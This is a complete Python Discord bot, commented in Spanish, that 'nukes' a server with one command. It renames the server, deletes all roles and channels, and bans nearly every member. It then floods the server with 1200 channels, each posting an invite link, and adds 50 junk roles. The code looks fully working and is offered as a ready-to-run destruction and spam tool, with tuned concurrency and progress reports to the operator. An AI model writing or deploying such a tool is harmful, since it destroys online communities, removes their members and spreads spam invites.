import os
import asyncio
import logging
import random

import discord
from discord.ext import commands
from aiohttp import web

# ============================== CONFIG ==============================
PREFIX = os.getenv("PREFIX", "!")

NOMBRE_SERVIDOR = "NUKED BY VENICE"          # nuevo nombre del server
NOMBRE_CANAL_BASE = "link-gratis"            # base de los canales (se numera)
CANTIDAD_CANALES = 1200                      # cuántos canales crear
LINK = "https://discord.gg/TU-INVITACION"    # lo que se manda en cada canal

NOMBRES_ROLES = [f"role-{i}" for i in range(1, 51)]   # 50 nombres de roles
CANTIDAD_ROLES = 50

MOTIVO = "Nuke"
BORRAR_MENSAJES_SEGUNDOS = 0   # 86400 = 1 día, 604800 = 7 días
CONFIRMAR = True

CONCURRENCIA_CANALES = 20
CONCURRENCIA_BORRADO = 15
# ====================================================================

logging.basicConfig(level=logging.INFO, format="%(asctime)s %(levelname)s %(name)s: %(message)s")
log = logging.getLogger("nuke")

TOKEN = os.getenv("NUKE_TOKEN")

intents = discord.Intents.default()
intents.members = True
intents.message_content = True
intents.guilds = True

bot = commands.Bot(command_prefix=PREFIX, intents=intents, help_command=None)

NUKE_EN_CURSO = False


# ---------------------------------------------------------------- utils

async def map_limit(items, factory, limit):
    sem = asyncio.Semaphore(limit)

    async def runner(x):
        async with sem:
            return await factory(x)

    return await asyncio.gather(*(runner(x) for x in items), return_exceptions=True)


class Reporte:
    """Manda progreso por DM y, si falla, por el canal del comando."""

    def __init__(self, ctx):
        self.ctx = ctx
        self.dm = None
        self.canal_msg = None
        self._lock = asyncio.Lock()

    async def iniciar(self, texto):
        try:
            self.dm = await self.ctx.author.send(texto)
        except discord.HTTPException:
            self.dm = None
            try:
                self.canal_msg = await self.ctx.send(texto)
            except discord.HTTPException:
                self.canal_msg = None

    async def update(self, texto):
        async with self._lock:
            for msg in (self.dm, self.canal_msg):
                if not msg:
                    continue
                try:
                    await msg.edit(content=texto)
                except discord.HTTPException:
                    pass


# ---------------------------------------------------------------- comando

@bot.command(name="nuke", aliases=["boom"])
@commands.guild_only()
@commands.has_permissions(administrator=True)
@commands.bot_has_permissions(administrator=True)
async def nuke(ctx):
    global NUKE_EN_CURSO
    if NUKE_EN_CURSO:
        return await ctx.send("Ya hay un nuke en curso, espera.")

    guild = ctx.guild
    yo = guild.me

    if CONFIRMAR:
        await ctx.send(
            f"💥 **NUKE en `{guild.name}`**\n"
            f"Se renombra el server, se borran roles y canales, se banean ~{guild.member_count} miembros "
            f"y se crean {CANTIDAD_CANALES} canales + {CANTIDAD_ROLES} roles.\n"
            f"Escribe `si` en 20s para confirmar."
        )

        def check(m):
            return m.author == ctx.author and m.channel == ctx.channel and m.content.strip().lower() in ("si", "sí")

        try:
            await bot.wait_for("message", check=check, timeout=20)
        except asyncio.TimeoutError:
            return await ctx.send("Cancelado.")

    NUKE_EN_CURSO = True
    rep = Reporte(ctx)
    await rep.iniciar("💥 Nuke iniciado, te reporto por aquí.")

    try:
        # 1) Renombrar server
        await rep.update("1/5 · Renombrando servidor...")
        try:
            await guild.edit(name=NOMBRE_SERVIDOR, reason=MOTIVO)
        except discord.HTTPException as e:
            await rep.update(f"1/5 · No pude renombrar el server: {e}")

        # 2) Borrar roles (se salta @everyone y los gestionados)
        await rep.update("2/5 · Borrando roles...")
        roles_borrables = [r for r in guild.roles if not r.is_default() and not r.managed]
        borrados = 0
        saltados = len(guild.roles) - len(roles_borrables)

        async def borrar_rol(r):
            nonlocal borrados
            try:
                await r.delete(reason=MOTIVO)
                borrados += 1
            except discord.HTTPException:
                pass

        await map_limit(roles_borrables, borrar_rol, CONCURRENCIA_BORRADO)
        await rep.update(f"2/5 · Roles borrados: {borrados} (saltados {saltados})")

        # 3) Banear a todos menos tú y el bot
        excluir = {yo.id, ctx.author.id, guild.owner_id}
        ids = [m.id for m in guild.members if m.id not in excluir]
        baneados = 0
        fallidos = 0

        for i in range(0, len(ids), 100):
            crudos = ids[i:i + 100]
            chunk = [discord.Object(id=uid) for uid in crudos]
            try:
                await guild.bulk_ban(chunk, reason=MOTIVO, delete_message_seconds=BORRAR_MENSAJES_SEGUNDOS)
                baneados += len(chunk)
            except discord.HTTPException:
                for uid in crudos:
                    try:
                        await guild.ban(discord.Object(id=uid), reason=MOTIVO, delete_message_seconds=BORRAR_MENSAJES_SEGUNDOS)
                        baneados += 1
                    except discord.HTTPException:
                        fallidos += 1
            await rep.update(f"3/5 · Baneados: {baneados} / {len(ids)} (fallidos {fallidos})")

        # 4) Borrar todos los canales
        await rep.update("4/5 · Borrando canales...")
        canales = list(guild.channels)
        canales_borrados = 0

        async def borrar_canal(c):
            nonlocal canales_borrados
            try:
                await c.delete(reason=MOTIVO)
                canales_borrados += 1
            except discord.HTTPException:
                pass

        await map_limit(canales, borrar_canal, CONCURRENCIA_BORRADO)
        await rep.update(f"4/5 · Canales borrados: {canales_borrados}")

        # 5) Crear canales + link
        await rep.update("5/5 · Creando canales y mandando el link...")
        creados = 0
        con_link = 0

        async def crear(i):
            nonlocal creados, con_link
            nombre = f"{NOMBRE_CANAL_BASE}-{i:04d}"
            try:
                canal = await guild.create_text_channel(nombre, reason=MOTIVO)
                creados += 1
            except discord.HTTPException:
                return
            try:
                await canal.send(LINK)
                con_link += 1
            except discord.HTTPException:
                pass

        tareas = [crear(i) for i in range(1, CANTIDAD_CANALES + 1)]
        for i in range(0, len(tareas), 50):
            await asyncio.gather(*tareas[i:i + 50])
            await rep.update(f"5/5 · Canales: {creados}/{CANTIDAD_CANALES} · con link: {con_link}")

        # Roles nuevos
        await rep.update("5/5 · Creando roles...")
        roles_creados = 0

        async def crear_rol(nombre):
            nonlocal roles_creados
            try:
                await guild.create_role(name=nombre[:100], colour=discord.Colour.random(), reason=MOTIVO)
                roles_creados += 1
            except discord.HTTPException:
                pass

        nombres = [NOMBRES_ROLES[i % len(NOMBRES_ROLES)] for i in range(CANTIDAD_ROLES)]
        await map_limit(nombres, crear_rol, 10)

        await rep.update(
            "✅ **Nuke terminado**\n"
            f"Roles: {borrados} borrados / {roles_creados} creados\n"
            f"Miembros: {baneados} baneados, {fallidos} fallidos\n"
            f"Canales: {canales_borrados} borrados / {creados} creados ({con_link} con link)\n"
            f"Server: `{guild.name}`"
        )
    except Exception as e:
        log.exception("fallo en nuke")
        await rep.update(f"❌ Nuke interrumpido: `{e!r}`")
    finally:
        NUKE_EN_CURSO = False


@nuke.error
async def nuke_error(ctx, error):
    if isinstance(error, commands.MissingPermissions):
        await ctx.send("Necesitas **Administrador**.")
    elif isinstance(error, commands.BotMissingPermissions):
        await ctx.send("Me falta **Administrador**.")
    elif isinstance(error, commands.NoPrivateMessage):
        await ctx.send("Solo en servidores.")
    else:
        await ctx.send(f"Error: `{error}`")


# ---------------------------------------------------------------- eventos / web

@bot.event
async def on_ready():
    log.info("Conectado como %s (%s)", bot.user, bot.user.id)


async def health(_request):
    return web.Response(text="ok")


async def arrancar_web():
    app = web.Application()
    app.router.add_get("/", health)
    runner = web.AppRunner(app)
    await runner.setup()
    puerto = int(os.getenv("PORT", "8080"))
    await web.TCPSite(runner, "0.0.0.0", puerto).start()
    log.info("health en :%s", puerto)


async def main():
    if not TOKEN:
        raise SystemExit("Falta DISCORD_TOKEN")
    async with bot:
        await arrancar_web()
        await bot.start(TOKEN)


if __name__ == "__main__":
    asyncio.run(main())